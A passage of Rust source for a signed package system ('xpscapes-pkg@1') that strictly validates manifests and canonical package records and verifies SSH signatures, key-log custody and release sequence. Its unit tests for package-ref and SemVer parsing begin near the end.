            None => None,
        };
        let notes = match json_opt_str(&rm, "notes", "references[]")? {
            Some(n) => {
                if n.encode_utf16().count() > 512 {
                    return Err(PkgError::BadRequest(
                        "references[].notes must be at most 512 characters.".into(),
                    ));
                }
                Some(n.to_owned())
            }
            None => None,
        };

        out.push(PackageReference {
            kind,
            title: title.trim().to_owned(),
            url,
            ref_id,
            publisher,
            notes,
        });
    }
    Ok(out)
}

/// Strictly parses and validates an `xpscapes.pkg.json` (`xpscapes-pkg@1`) manifest.
/// Fail-closed: rejects unknown fields (such as `postinstall` or `scripts`), duplicate keys,
/// control/bidi chars, non-HTTPS references, proprietary licenses, and unsafe entrypoint paths.
pub fn read_package_manifest_json(json_str: &str) -> Result<PackageManifest, PkgError> {
    if json_str.len() > MAX_PKG_MANIFEST_BYTES {
        return Err(PkgError::TooLarge(format!(
            "Package manifest exceeds {MAX_PKG_MANIFEST_BYTES} bytes."
        )));
    }
    if json_str.starts_with('\u{FEFF}') {
        return Err(PkgError::BadRequest(
            "Package manifest must not contain a UTF-8 BOM.".into(),
        ));
    }
    let root = parse_json(json_str)
        .map_err(|e| PkgError::BadRequest(format!("Invalid package manifest JSON: {e}")))?;

    const ALLOWED: [&str; 15] = [
        "format",
        "name",
        "kind",
        "version",
        "title",
        "description",
        "runtime",
        "license",
        "attribution",
        "tags",
        "capabilities",
        "references",
        "dependencies",
        "entrypoints",
        "requires",
    ];
    let map = json_object_checked(&root, &ALLOWED, "manifest")?;

    let format = json_req_str(&map, "format", "manifest")?;
    if format != PKG_FORMAT {
        return Err(PkgError::BadRequest(format!(
            "Expected manifest.format == \"{PKG_FORMAT}\", got \"{format}\"."
        )));
    }

    let name = json_req_str(&map, "name", "manifest")?;
    if !is_valid_slug(name) {
        return Err(PkgError::BadRequest(format!(
            "Invalid manifest.name slug: {name}"
        )));
    }

    let kind_str = json_req_str(&map, "kind", "manifest")?;
    let kind = PackageKind::parse(kind_str)
        .ok_or_else(|| PkgError::BadRequest(format!("Invalid manifest.kind: {kind_str}")))?;

    let version = json_req_str(&map, "version", "manifest")?;
    let _ = parse_semver(version)?;

    let title = json_req_str(&map, "title", "manifest")?;
    if title.trim().is_empty() || title.encode_utf16().count() > 96 {
        return Err(PkgError::BadRequest(
            "manifest.title must be 1..96 characters.".into(),
        ));
    }

    let description = json_req_str(&map, "description", "manifest")?;
    if description.trim().is_empty() || description.encode_utf16().count() > 512 {
        return Err(PkgError::BadRequest(
            "manifest.description must be 1..512 characters.".into(),
        ));
    }

    let runtime_str = json_req_str(&map, "runtime", "manifest")?;
    let runtime = PackageRuntime::parse(runtime_str).ok_or_else(|| {
        PkgError::BadRequest(format!("Invalid manifest.runtime: {runtime_str}"))
    })?;

    let license = json_req_str(&map, "license", "manifest")?;
    if !is_open_spdx_license(license) {
        return Err(PkgError::BadRequest(format!(
            "manifest.license must be an open SPDX license identifier: {license}"
        )));
    }

    let attr_val = map
        .get("attribution")
        .ok_or_else(|| PkgError::BadRequest("Missing required field manifest.attribution.".into()))?;
    let attribution = parse_attribution_json(attr_val)?;

    let mut tags = Vec::new();
    if let Some(raw_tags) = map.get("tags") {
        let Some(arr) = raw_tags.as_array() else {
            return Err(PkgError::BadRequest("manifest.tags must be an array.".into()));
        };
        if arr.len() > MAX_PKG_TAGS {
            return Err(PkgError::BadRequest(format!(
                "manifest.tags exceeds maximum of {MAX_PKG_TAGS}."
            )));
        }
        let mut seen = BTreeSet::new();
        for t in arr {
            let Some(ts) = t.as_str() else {
                return Err(PkgError::BadRequest("Every tag must be a string.".into()));
            };
            if !is_valid_slug(ts) {
                return Err(PkgError::BadRequest(format!("Invalid tag slug: {ts}")));
            }
            if !seen.insert(ts) {
                return Err(PkgError::BadRequest(format!("Duplicate tag: {ts}")));
            }
            tags.push(ts.to_owned());
        }
    }

    let mut capabilities = Vec::new();
    if let Some(raw_caps) = map.get("capabilities") {
        let Some(arr) = raw_caps.as_array() else {
            return Err(PkgError::BadRequest(
                "manifest.capabilities must be an array.".into(),
            ));
        };
        if arr.len() > MAX_PKG_CAPABILITIES {
            return Err(PkgError::BadRequest(format!(
                "manifest.capabilities exceeds maximum of {MAX_PKG_CAPABILITIES}."
            )));
        }
        let mut seen = BTreeSet::new();
        for c in arr {
            let Some(cs) = c.as_str() else {
                return Err(PkgError::BadRequest(
                    "Every capability must be a string.".into(),
                ));
            };
            if !is_valid_capability(cs) {
                return Err(PkgError::BadRequest(format!(
                    "Invalid capability name: {cs}"
                )));
            }
            if !seen.insert(cs) {
                return Err(PkgError::BadRequest(format!("Duplicate capability: {cs}")));
            }
            capabilities.push(cs.to_owned());
        }
    }

    let references = match map.get("references") {
        Some(v) => parse_references_json(v)?,
        None => Vec::new(),
    };

    let mut dependencies = BTreeMap::new();
    if let Some(raw_deps) = map.get("dependencies") {
        let Some(entries) = raw_deps.as_object() else {
            return Err(PkgError::BadRequest(
                "manifest.dependencies must be an object.".into(),
            ));
        };
        if entries.len() > MAX_PKG_DEPENDENCIES {
            return Err(PkgError::BadRequest(format!(
                "manifest.dependencies exceeds maximum of {MAX_PKG_DEPENDENCIES}."
            )));
        }
        for (dep_ref, range_val) in entries {
            let _ = parse_package_ref(dep_ref)?;
            let Some(range_str) = range_val.as_str() else {
                return Err(PkgError::BadRequest(format!(
                    "Dependency range for {dep_ref} must be a string."
                )));
            };
            if !is_valid_semver_range(range_str) {
                return Err(PkgError::BadRequest(format!(
                    "Invalid SemVer range for dependency {dep_ref}: {range_str}"
                )));
            }
            if dependencies
                .insert(dep_ref.clone(), range_str.to_owned())
                .is_some()
            {
                return Err(PkgError::BadRequest(format!(
                    "Duplicate dependency key: {dep_ref}"
                )));
            }
        }
    }

    let mut entrypoints = BTreeMap::new();
    if let Some(raw_eps) = map.get("entrypoints") {
        let Some(entries) = raw_eps.as_object() else {
            return Err(PkgError::BadRequest(
                "manifest.entrypoints must be an object.".into(),
            ));
        };
        if entries.len() > MAX_PKG_ENTRYPOINTS {
            return Err(PkgError::BadRequest(format!(
                "manifest.entrypoints exceeds maximum of {MAX_PKG_ENTRYPOINTS}."
            )));
        }
        for (slot, path_val) in entries {
            if !is_valid_entrypoint_slot(slot) {
                return Err(PkgError::BadRequest(format!(
                    "Invalid entrypoint slot name: {slot}"
                )));
            }
            let Some(path_str) = path_val.as_str() else {
                return Err(PkgError::BadRequest(format!(
                    "Entrypoint path for {slot} must be a string."
                )));
            };
            if !is_safe_relative_path(path_str) {
                return Err(PkgError::BadRequest(format!(
                    "Unsafe entrypoint path for {slot}: {path_str}"
                )));
            }
            if entrypoints
                .insert(slot.clone(), path_str.to_owned())
                .is_some()
            {
                return Err(PkgError::BadRequest(format!(
                    "Duplicate entrypoint slot: {slot}"
                )));
            }
        }
    }

    let requires = if let Some(raw_req) = map.get("requires") {
        const REQ_ALLOWED: [&str; 1] = ["scapeCore"];
        let rm = json_object_checked(raw_req, &REQ_ALLOWED, "manifest.requires")?;
        let scape_core = match json_opt_str(&rm, "scapeCore", "manifest.requires")? {
            Some(r) => {
                if !is_valid_semver_range(r) {
                    return Err(PkgError::BadRequest(format!(
                        "Invalid manifest.requires.scapeCore SemVer range: {r}"
                    )));
                }
                Some(r.to_owned())
            }
            None => None,
        };
        Some(PackageRequires { scape_core })
    } else {
        None
    };

    Ok(PackageManifest {
        format: format.to_owned(),
        name: name.to_owned(),
        kind,
        version: version.to_owned(),
        title: title.trim().to_owned(),
        description: description.trim().to_owned(),
        runtime,
        license: license.to_owned(),
        attribution,
        tags,
        capabilities,
        references,
        dependencies,
        entrypoints,
        requires,
    })
}

// --- Canonical csexp1 signed package records (`xpscapes-pkg@1`) ---

fn csexp_require_str<'a>(val: &'a CanonicalValue, msg: &str) -> Result<&'a str, PkgError> {
    match val {
        CanonicalValue::Str(s) => {
            if !is_nfc(s) || !is_safe_text(s) {
                return Err(PkgError::BadRequest(
                    "Package record text must be safe NFC text.".into(),
                ));
            }
            Ok(s.as_str())
        }
        _ => Err(PkgError::BadRequest(msg.into())),
    }
}

fn csexp_require_i64(val: &CanonicalValue, msg: &str) -> Result<i64, PkgError> {
    match val {
        CanonicalValue::Int(n) => Ok(*n),
        _ => Err(PkgError::BadRequest(msg.into())),
    }
}

fn encode_attribution_csexp(attr: &PackageAttribution) -> Result<CanonicalValue, PkgError> {
    let mut m = BTreeMap::new();
    m.insert("author".to_owned(), CanonicalValue::Str(attr.author.clone()));
    if let Some(p) = &attr.person {
        m.insert("person".to_owned(), CanonicalValue::Str(p.clone()));
    }
    if !attr.sources.is_empty() {
        let mut srcs = Vec::with_capacity(attr.sources.len());
        for src in &attr.sources {
            let mut sm = BTreeMap::new();
            if let Some(a) = &src.author {
                sm.insert("author".to_owned(), CanonicalValue::Str(a.clone()));
            }
            sm.insert("label".to_owned(), CanonicalValue::Str(src.label.clone()));
            sm.insert(
                "license".to_owned(),
                CanonicalValue::Str(src.license.clone()),
            );
            if let Some(u) = &src.url {
                sm.insert("url".to_owned(), CanonicalValue::Str(u.clone()));
            }
            srcs.push(c_record("map@1", sm).map_err(|e| PkgError::BadRequest(e.to_string()))?);
        }
        m.insert("sources".to_owned(), CanonicalValue::List(srcs));
    }
    c_record("map@1", m).map_err(|e| PkgError::BadRequest(e.to_string()))
}

fn decode_attribution_csexp(val: &CanonicalValue) -> Result<PackageAttribution, PkgError> {
    let rec = read_canonical_record(val, Some("map@1"))
        .map_err(|_| PkgError::BadRequest("package attribution must be a canonical map.".into()))?;
    const ALLOWED: [&str; 3] = ["author", "person", "sources"];
    for k in rec.fields.keys() {
        if !ALLOWED.contains(k) {
            return Err(PkgError::BadRequest(format!(
                "Unexpected field in package attribution: {k}"
            )));
        }
    }
    let author_v = rec
        .fields
        .get("author")
        .ok_or_else(|| PkgError::BadRequest("Missing package attribution.author.".into()))?;
    let author = csexp_require_str(author_v, "package attribution.author must be a string.")?;
    if author.trim().is_empty() || author.encode_utf16().count() > 120 {
        return Err(PkgError::BadRequest(
            "package attribution.author must be 1..120 characters.".into(),
        ));
    }
    let person = match rec.fields.get("person") {
        Some(v) => {
            let p = csexp_require_str(v, "package attribution.person must be keylog1:<64 hex>.")?;
            if !is_valid_keylog_id(p) {
                return Err(PkgError::BadRequest(
                    "package attribution.person must be keylog1:<64 hex>.".into(),
                ));
            }
            Some(p.to_owned())
        }
        None => None,
    };
    let mut sources = Vec::new();
    if let Some(sv) = rec.fields.get("sources") {
        let CanonicalValue::List(list) = sv else {
            return Err(PkgError::BadRequest(
                "package attribution.sources must be a list.".into(),
            ));
        };
        if list.len() > MAX_PKG_SOURCES {
            return Err(PkgError::BadRequest(format!(
                "package attribution.sources exceeds {MAX_PKG_SOURCES}."
            )));
        }
        const SRC_ALLOWED: [&str; 4] = ["label", "author", "url", "license"];
        for item in list {
            let sr = read_canonical_record(item, Some("map@1")).map_err(|_| {
                PkgError::BadRequest("Each attribution source must be a canonical map.".into())
            })?;
            for k in sr.fields.keys() {
                if !SRC_ALLOWED.contains(k) {
                    return Err(PkgError::BadRequest(format!(
                        "Unexpected field in attribution source: {k}"
                    )));
                }
            }
            let label = csexp_require_str(
                sr.fields
                    .get("label")
                    .ok_or_else(|| PkgError::BadRequest("Missing attribution source label.".into()))?,
                "Invalid attribution source label.",
            )?;
            if label.trim().is_empty() || label.encode_utf16().count() > 160 {
                return Err(PkgError::BadRequest(
                    "attribution source label must be 1..160 characters.".into(),
                ));
            }
            let src_author = match sr.fields.get("author") {
                Some(av) => {
                    let a = csexp_require_str(av, "Invalid attribution source author.")?;
                    if a.trim().is_empty() || a.encode_utf16().count() > 120 {
                        return Err(PkgError::BadRequest(
                            "attribution source author must be 1..120 characters.".into(),
                        ));
                    }
                    Some(a.trim().to_owned())
                }
                None => None,
            };
            let url = match sr.fields.get("url") {
                Some(uv) => {
                    let u = csexp_require_str(uv, "Invalid attribution source URL.")?;
                    if !is_valid_https_url(u) {
                        return Err(PkgError::BadRequest(
                            "attribution source url must be https:// without credentials.".into(),
                        ));
                    }
                    Some(u.to_owned())
                }
                None => None,
            };
            let license = csexp_require_str(
                sr.fields
                    .get("license")
                    .ok_or_else(|| PkgError::BadRequest("Missing attribution source license.".into()))?,
                "Invalid attribution source license.",
            )?;
            if !is_open_spdx_license(license) {
                return Err(PkgError::BadRequest(format!(
                    "attribution source license must be an open SPDX license: {license}"
                )));
            }
            sources.push(PackageSource {
                label: label.trim().to_owned(),
                author: src_author,
                url,
                license: license.to_owned(),
            });
        }
    }
    Ok(PackageAttribution {
        author: author.trim().to_owned(),
        person,
        sources,
    })
}

/// Encodes a `PackageRecordBody` into canonical `csexp1` (`map@1`) bytes.
pub fn encode_package_record(body: &PackageRecordBody) -> Result<Vec<u8>, PkgError> {
    let mut fields = BTreeMap::new();
    fields.insert(
        "attribution".to_owned(),
        encode_attribution_csexp(&body.attribution)?,
    );
    fields.insert("author".to_owned(), CanonicalValue::Str(body.author.clone()));
    fields.insert(
        "description".to_owned(),
        CanonicalValue::Str(body.description.clone()),
    );
    fields.insert("issued".to_owned(), CanonicalValue::Str(body.issued.clone()));
    fields.insert("kind".to_owned(), CanonicalValue::Str(body.kind.clone()));
    fields.insert(
        "license".to_owned(),
        CanonicalValue::Str(body.license.clone()),
    );
    fields.insert(
        "manifest".to_owned(),
        CanonicalValue::Str(body.manifest.clone()),
    );
    fields.insert("name".to_owned(), CanonicalValue::Str(body.name.clone()));
    fields.insert(
        "package".to_owned(),
        match &body.package {
            Some(p) => CanonicalValue::Str(p.clone()),
            None => CanonicalValue::Null,
        },
    );
    fields.insert(
        "packageKind".to_owned(),
        CanonicalValue::Str(body.package_kind.as_str().to_owned()),
    );
    fields.insert(
        "previous".to_owned(),
        match &body.previous {
            Some(p) => CanonicalValue::Str(p.clone()),
            None => CanonicalValue::Null,
        },
    );
    fields.insert(
        "runtime".to_owned(),
        CanonicalValue::Str(body.runtime.as_str().to_owned()),
    );
    fields.insert("sequence".to_owned(), CanonicalValue::Int(body.sequence));
    if let Some(tags) = &body.tags {
        fields.insert(
            "tags".to_owned(),
            CanonicalValue::List(tags.iter().map(|t| CanonicalValue::Str(t.clone())).collect()),
        );
    }
    fields.insert("title".to_owned(), CanonicalValue::Str(body.title.clone()));
    fields.insert("tree".to_owned(), CanonicalValue::Str(body.tree.clone()));
    fields.insert("v".to_owned(), CanonicalValue::Int(body.v));
    fields.insert(
        "version".to_owned(),
        CanonicalValue::Str(body.version.clone()),
    );

    let root = c_record("map@1", fields).map_err(|e| PkgError::BadRequest(e.to_string()))?;
    encode_canonical(&root).map_err(|e| PkgError::BadRequest(e.to_string()))
}

/// Parses and validates canonical `csexp1` bytes of an `xpscapes-pkg@1` record,
/// populating `package` via `derive_package_id(bytes)` when `sequence == 0`.
pub fn read_package_record(bytes: &[u8]) -> Result<PackageRecord, PkgError> {
    if bytes.len() > MAX_PKG_RECORD_BYTES {
        return Err(PkgError::TooLarge("Package record exceeds 64 KiB.".into()));
    }
    let root = decode_canonical(bytes).map_err(|e| PkgError::BadRequest(e.to_string()))?;
    let reencoded = encode_canonical(&root).map_err(|e| PkgError::BadRequest(e.to_string()))?;
    if reencoded.as_slice() != bytes {
        return Err(PkgError::BadRequest(
            "Package record is not in canonical csexp1 form.".into(),
        ));
    }
    let rec = read_canonical_record(&root, Some("map@1"))
        .map_err(|_| PkgError::BadRequest("Package record must be a canonical map.".into()))?;

    const REQUIRED: [&str; 17] = [
        "v",
        "kind",
        "package",
        "sequence",
        "previous",
        "author",
        "name",
        "packageKind",
        "version",
        "title",
        "description",
        "runtime",
        "license",
        "tree",
        "manifest",
        "attribution",
        "issued",
    ];
    const ALLOWED: [&str; 18] = [
        "v",
        "kind",
        "package",
        "sequence",
        "previous",
        "author",
        "name",
        "packageKind",
        "version",
        "title",
        "description",
        "runtime",
        "license",
        "tree",
        "manifest",
        "attribution",
        "tags",
        "issued",
    ];
    for key in rec.fields.keys() {
        if !ALLOWED.contains(key) {
            return Err(PkgError::BadRequest(format!(
                "Unexpected field in package record: {key}"
            )));
        }
    }
    for req in REQUIRED {
        if !rec.fields.contains_key(req) {
            return Err(PkgError::BadRequest(format!(
                "Missing required field in package record: {req}"
            )));
        }
    }

    let v = csexp_require_i64(rec.fields["v"], "Expected v:1 and kind:\"package\".")?;
    let kind = csexp_require_str(rec.fields["kind"], "Expected v:1 and kind:\"package\".")?;
    if v != 1 || kind != "package" {
        return Err(PkgError::BadRequest(
            "Expected v:1 and kind:\"package\".".into(),
        ));
    }

    let sequence = csexp_require_i64(
        rec.fields["sequence"],
        "package sequence must be a non-negative integer.",
    )?;
    if !(0..MAX_PKG_HISTORY).contains(&sequence) {
        return Err(PkgError::BadRequest(format!(
            "package sequence must be in 0..{MAX_PKG_HISTORY}."
        )));
    }

    let (package_opt, previous) = if sequence == 0 {
        if *rec.fields["previous"] != CanonicalValue::Null {
            return Err(PkgError::BadRequest(
                "package sequence 0 must have previous: null.".into(),
            ));
        }
        if *rec.fields["package"] != CanonicalValue::Null {
            return Err(PkgError::BadRequest(
                "package sequence 0 must have package: null (ID is derived from genesis bytes)."
                    .into(),
            ));
        }
        (None, None)
    } else {
        let prev = csexp_require_str(
            rec.fields["previous"],
            "package sequence > 0 must reference previous stmt1:<64 hex>.",
        )?;
        if !is_valid_stmt_id(prev) {
            return Err(PkgError::BadRequest(
                "package sequence > 0 must reference previous stmt1:<64 hex>.".into(),
            ));
        }
        let pid = csexp_require_str(
            rec.fields["package"],
            "package sequence > 0 must carry pkg1:<64 hex>.",
        )?;
        if !is_package_id(pid) {
            return Err(PkgError::BadRequest(
                "package sequence > 0 must carry pkg1:<64 hex>.".into(),
            ));
        }
        (Some(pid.to_owned()), Some(prev.to_owned()))
    };

    let author = csexp_require_str(rec.fields["author"], "Invalid package author ID.")?;
    if !is_valid_keylog_id(author) {
        return Err(PkgError::BadRequest(
            "package author must be keylog1:<64 hex>.".into(),
        ));
    }
    let name = csexp_require_str(rec.fields["name"], "Invalid package name.")?;
    if !is_valid_slug(name) {
        return Err(PkgError::BadRequest(format!(
            "Invalid package name slug: {name}"
        )));
    }
    let pk_str = csexp_require_str(rec.fields["packageKind"], "Invalid packageKind.")?;
    let package_kind = PackageKind::parse(pk_str)
        .ok_or_else(|| PkgError::BadRequest(format!("Invalid packageKind: {pk_str}")))?;
    let version = csexp_require_str(rec.fields["version"], "Invalid package version.")?;
    let _ = parse_semver(version)?;

    let title = csexp_require_str(rec.fields["title"], "Invalid package title.")?;
    if title.trim().is_empty() || title.encode_utf16().count() > 96 {
        return Err(PkgError::BadRequest(
            "package title must be 1..96 characters.".into(),
        ));
    }
    let description = csexp_require_str(rec.fields["description"], "Invalid package description.")?;
    if description.trim().is_empty() || description.encode_utf16().count() > 512 {
        return Err(PkgError::BadRequest(
            "package description must be 1..512 characters.".into(),
        ));
    }

    let rt_str = csexp_require_str(rec.fields["runtime"], "Invalid package runtime.")?;
    let runtime = PackageRuntime::parse(rt_str)
        .ok_or_else(|| PkgError::BadRequest(format!("Invalid package runtime: {rt_str}")))?;

    let license = csexp_require_str(rec.fields["license"], "Invalid package license.")?;
    if !is_open_spdx_license(license) {
        return Err(PkgError::BadRequest(format!(
            "package license must be an open SPDX license: {license}"
        )));
    }

    let tree = csexp_require_str(rec.fields["tree"], "package tree must be tree1:<64 hex>.")?;
    if !is_valid_tree_id(tree) {
        return Err(PkgError::BadRequest(
            "package tree must be tree1:<64 hex>.".into(),
        ));
    }
    let manifest = csexp_require_str(
        rec.fields["manifest"],
        "package manifest must be sha256:<64 hex>.",
    )?;
    if !is_valid_sha256_id(manifest) {
        return Err(PkgError::BadRequest(
            "package manifest must be sha256:<64 hex>.".into(),
        ));
    }

    let attribution = decode_attribution_csexp(rec.fields["attribution"])?;

    let tags = if let Some(tv) = rec.fields.get("tags") {
        let CanonicalValue::List(list) = tv else {
            return Err(PkgError::BadRequest("package tags must be a list.".into()));
        };
        if list.len() > MAX_PKG_TAGS {
            return Err(PkgError::BadRequest(format!(
                "package tags exceeds maximum of {MAX_PKG_TAGS}."
            )));
        }
        let mut seen = BTreeSet::new();
        let mut out = Vec::with_capacity(list.len());
        for item in list {
            let ts = csexp_require_str(item, "Every package tag must be a string.")?;
            if !is_valid_slug(ts) {
                return Err(PkgError::BadRequest(format!("Invalid package tag: {ts}")));
            }
            if !seen.insert(ts) {
                return Err(PkgError::BadRequest(format!("Duplicate package tag: {ts}")));
            }
            out.push(ts.to_owned());
        }
        Some(out)
    } else {
        None
    };

    let issued = csexp_require_str(rec.fields["issued"], "Invalid package issued timestamp.")?;
    let _ = parse_iso_ms(issued, "package.issued")
        .map_err(|e| PkgError::BadRequest(e.message().to_owned()))?;

    let package = package_opt
        .clone()
        .unwrap_or_else(|| derive_package_id(bytes));

    Ok(PackageRecord {
        body: PackageRecordBody {
            v,
            kind: kind.to_owned(),
            package: package_opt,
            sequence,
            previous,
            author: author.to_owned(),
            name: name.to_owned(),
            package_kind,
            version: version.to_owned(),
            title: title.trim().to_owned(),
            description: description.trim().to_owned(),
            runtime,
            license: license.to_owned(),
            tree: tree.to_owned(),
            manifest: manifest.to_owned(),
            attribution,
            tags,
            issued: issued.to_owned(),
        },
        package,
    })
}

/// Strictly verifies the raw SSHSIG signature BEFORE parsing `csexp1` bytes
/// (`namespace: "xpscapes-pkg@1"`, `present: true`, `verified: true`).
pub fn verify_pkg_signature_only(
    stmt: &SignedPackageStatement,
) -> Result<PreVerifiedPackage, PkgError> {
    if stmt.signer.signature.len() > MAX_PKG_SIGNATURE_CHARS
        || stmt.signer.key.len() > MAX_PKG_KEY_CHARS
    {
        return Err(PkgError::TooLarge(
            "Package signer data is too large.".into(),
        ));
    }
    let max_b64 = MAX_PKG_RECORD_BYTES.div_ceil(3) * 4 + 4;
    if stmt.record_bytes_base64.len() > max_b64 {
        return Err(PkgError::TooLarge("Package record exceeds 64 KiB.".into()));
    }
    let record_bytes = decode_base64(&stmt.record_bytes_base64)
        .map_err(|_| PkgError::BadRequest("Invalid base64 in recordBytesBase64.".into()))?;
    if record_bytes.len() > MAX_PKG_RECORD_BYTES {
        return Err(PkgError::TooLarge("Package record exceeds 64 KiB.".into()));
    }

    let normalized_key = key_line(&stmt.signer.key).map_err(|_| {
        PkgError::BadRequest("Invalid signer public key in package statement.".into())
    })?;
    let pub_key = read_public_key(&normalized_key).map_err(|_| {
        PkgError::BadRequest("Invalid signer public key in package statement.".into())
    })?;

    let policy = SshSigPolicy {
        namespace: PKG_NAMESPACE.to_owned(),
        key: pub_key.blob.clone(),
        application: XPSCAPES_APPLICATION.to_owned(),
        present: true,
        verified: true,
        counter_above: None,
    };
    match verify_signature(&stmt.signer.signature, &record_bytes, &policy) {
        SshSigResult::Valid { .. } => Ok(PreVerifiedPackage {
            record_bytes,
            normalized_key,
            pub_key,
        }),
        SshSigResult::Invalid(reason) | SshSigResult::Unsupported(reason) => Err(
            PkgError::Forbidden(format!("package signature invalid: {reason}")),
        ),
    }
}

/// Validates pre-signature-verified package record bytes against KeyLog v2, human custody,
/// hardware policy, clock skew, and sequence continuity.
pub fn validate_verified_pkg_bytes<F>(
    stmt: &SignedPackageStatement,
    pre: &PreVerifiedPackage,
    previous: Option<&PreviousPackage>,
    now_ms: i64,
    require_hardware: bool,
    verify_author: F,
) -> Result<VerifiedPackageStatement, PkgError>
where
    F: FnOnce(&str) -> Option<LogState>,
{
    let record_bytes = pre.record_bytes.as_slice();
    let normalized_key = pre.normalized_key.as_str();
    let pub_key = &pre.pub_key;
    let record = read_package_record(record_bytes)?;

    let issued_ms = parse_iso_ms(&record.body.issued, "package.issued")
        .map_err(|e| PkgError::BadRequest(e.message().to_owned()))?;
    if issued_ms > now_ms.saturating_add(MAX_PKG_CLOCK_SKEW_MS) {
        return Err(PkgError::BadRequest(
            "package issued timestamp is in the future.".into(),
        ));
    }

    let author_log = verify_author(&record.body.author).ok_or_else(|| {
        PkgError::Forbidden("Author identity key log is not registered on this node.".into())
    })?;
    let stmt_id = statement_id(record_bytes);
    let entry_idx = match signer_at(
        &author_log,
        &stmt.signer.keylog,
        normalized_key,
        &stmt_id,
        None,
    ) {
        SignerCheck::Valid(idx) => idx,
        SignerCheck::Invalid(reason) | SignerCheck::CannotVerify(reason) => {
            return Err(PkgError::Forbidden(format!(
                "Author signer device rejected: {reason}"
            )));
        }
    };

    let devices_at_head = &author_log.entries[entry_idx].entry.devices;
    if !meets_human_custody(devices_at_head, normalized_key) {
        return Err(PkgError::Forbidden(
            "Package signer does not satisfy human custody policy for this identity.".into(),
        ));
    }

    if require_hardware && !suite_info(&pub_key.key_type).is_some_and(Suite::is_hardware) {
        return Err(PkgError::Forbidden(
            "Package statements require a hardware-backed human signing key.".into(),
        ));
    }

    if let Some(prev) = previous {
        if record.body.author != prev.author {
            return Err(PkgError::Forbidden(
                "Package author mismatch: another person cannot overwrite this pkg1 ID.".into(),
            ));
        }
        if record.body.name != prev.name || record.package != prev.package {
            return Err(PkgError::Conflict(
                "Package identity or slug mismatch against previous release.".into(),
            ));
        }
        if record.body.sequence != prev.sequence + 1
            || record.body.previous.as_deref() != Some(prev.id.as_str())
        {
            return Err(PkgError::Conflict(format!(
                "Package sequence conflict: expected sequence {} with previous {}.",
                prev.sequence + 1,
                prev.id
            )));
        }
    } else if record.body.sequence != 0 || record.body.previous.is_some() {
        return Err(PkgError::Conflict(
            "First statement for a package must have sequence 0 and previous: null.".into(),
        ));
    }

    let canonical_b64 = encode_base64(record_bytes);
    let approx_json = canonical_b64.len()
        + normalized_key.len()
        + stmt.signer.keylog.len()
        + stmt.signer.signature.len()
        + 128;
    if approx_json > MAX_PKG_STATEMENT_JSON_BYTES {
        return Err(PkgError::TooLarge("Package statement is too large.".into()));
    }

    Ok(VerifiedPackageStatement {
        id: stmt_id,
        record,
        statement: SignedPackageStatement {
            record_bytes_base64: canonical_b64,
            signer: PackageSigner {
                key: normalized_key.to_owned(),
                keylog: stmt.signer.keylog.clone(),
                signature: stmt.signer.signature.clone(),
            },
        },
    })
}

/// Strict verify-before-parse verification of a signed `xpscapes-pkg@1` statement.
pub fn verify_signed_package_statement<F>(
    stmt: &SignedPackageStatement,
    previous: Option<&PreviousPackage>,
    now_ms: i64,
    require_hardware: bool,
    verify_author: F,
) -> Result<VerifiedPackageStatement, PkgError>
where
    F: FnOnce(&str) -> Option<LogState>,
{
    let pre = verify_pkg_signature_only(stmt)?;
    validate_verified_pkg_bytes(
        stmt,
        &pre,
        previous,
        now_ms,
        require_hardware,
        verify_author,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample_keylog() -> String {
        format!("keylog1:{}", "a".repeat(64))
    }

    fn sample_pkg_id() -> String {
        format!("pkg1:{}", "b".repeat(64))
    }

    fn sample_tree_id() -> String {
        format!("tree1:{}", "c".repeat(64))
    }

    fn sample_sha256_id() -> String {
        format!("sha256:{}", "d".repeat(64))
    }

    #[test]
    fn parses_two_layer_package_refs_and_rejects_malformed() {
        assert_eq!(
            parse_package_ref("@studio/neon-synth").unwrap(),
            PackageRef::Alias {
                channel: "studio".into(),
                slug: "neon-synth".into(),
            }
        );
        let kl = sample_keylog();
        assert_eq!(
            parse_package_ref(&format!("{kl}/neon-synth")).unwrap(),
            PackageRef::Canonical {
                author: kl.clone(),
                slug: "neon-synth".into(),
            }
        );
        let pid = sample_pkg_id();
        assert_eq!(
            parse_package_ref(&pid).unwrap(),
            PackageRef::Digest { id: pid }
        );

        // Single-char slugs allowed by ^[a-z0-9](?:[a-z0-9-]{0,62}[a-z0-9])?$
        assert!(parse_package_ref("@a/0").is_ok());

        // Malformed rejected
        assert!(parse_package_ref("neon-synth").is_err());
        assert!(parse_package_ref("@Bad/slug").is_err());
        assert!(parse_package_ref("@chan/-slug").is_err());
        assert!(parse_package_ref("@chan/slug-").is_err());
        assert!(parse_package_ref("@chan/a/b").is_err());
        assert!(parse_package_ref("pkg1:short").is_err());
        assert!(parse_package_ref(&format!("{kl}/../escape")).is_err());
    }

    #[test]
    fn semver_parsing_comparison_ranges_and_classification() {
        let v100 = parse_semver("1.0.0").unwrap();
        let v101 = parse_semver("1.0.1").unwrap();
        let v120 = parse_semver("1.2.0").unwrap();
        let v200 = parse_semver("2.0.0").unwrap();
        let v_pre1 = parse_semver("1.0.0-alpha.1").unwrap();
        let v_pre2 = parse_semver("1.0.0-alpha.2").unwrap();
        let v_pre_beta = parse_semver("1.0.0-beta.1").unwrap();
        let v_build = parse_semver("1.0.0+build.42").unwrap();

        assert_eq!(compare_semver(&v100, &v_build), Ordering::Equal);
        assert_eq!(compare_semver(&v_pre1, &v_pre2), Ordering::Less);
        assert_eq!(compare_semver(&v_pre2, &v_pre_beta), Ordering::Less);
        assert_eq!(compare_semver(&v_pre_beta, &v100), Ordering::Less);

        assert!(satisfies_semver_range(&v120, "^1.0.0"));
        assert!(!satisfies_semver_range(&v200, "^1.0.0"));
        assert!(satisfies_semver_range(&v101, "~1.0.0"));
        assert!(!satisfies_semver_range(&v120, "~1.0.0"));
        assert!(satisfies_semver_range(&v120, "1.2.0"));
        assert!(!satisfies_semver_range(&v101, "1.2.0"));
        assert!(satisfies_semver_range(&v200, "*"));
        assert!(!satisfies_semver_range(&v_pre1, "*"));

        // 0.x caret semantics
        let v023 = parse_semver("0.2.3").unwrap();
        let v029 = parse_semver("0.2.9").unwrap();
        let v030 = parse_semver("0.3.0").unwrap();
        assert!(satisfies_semver_range(&v029, "^0.2.3"));
        assert!(!satisfies_semver_range(&v030, "^0.2.3"));
        assert!(satisfies_semver_range(&v023, "^0.2.3"));

        assert_eq!(classify_semver_update(&v100, &v100), SemverUpdate::Same);
        assert_eq!(classify_semver_update(&v120, &v100), SemverUpdate::Downgrade);
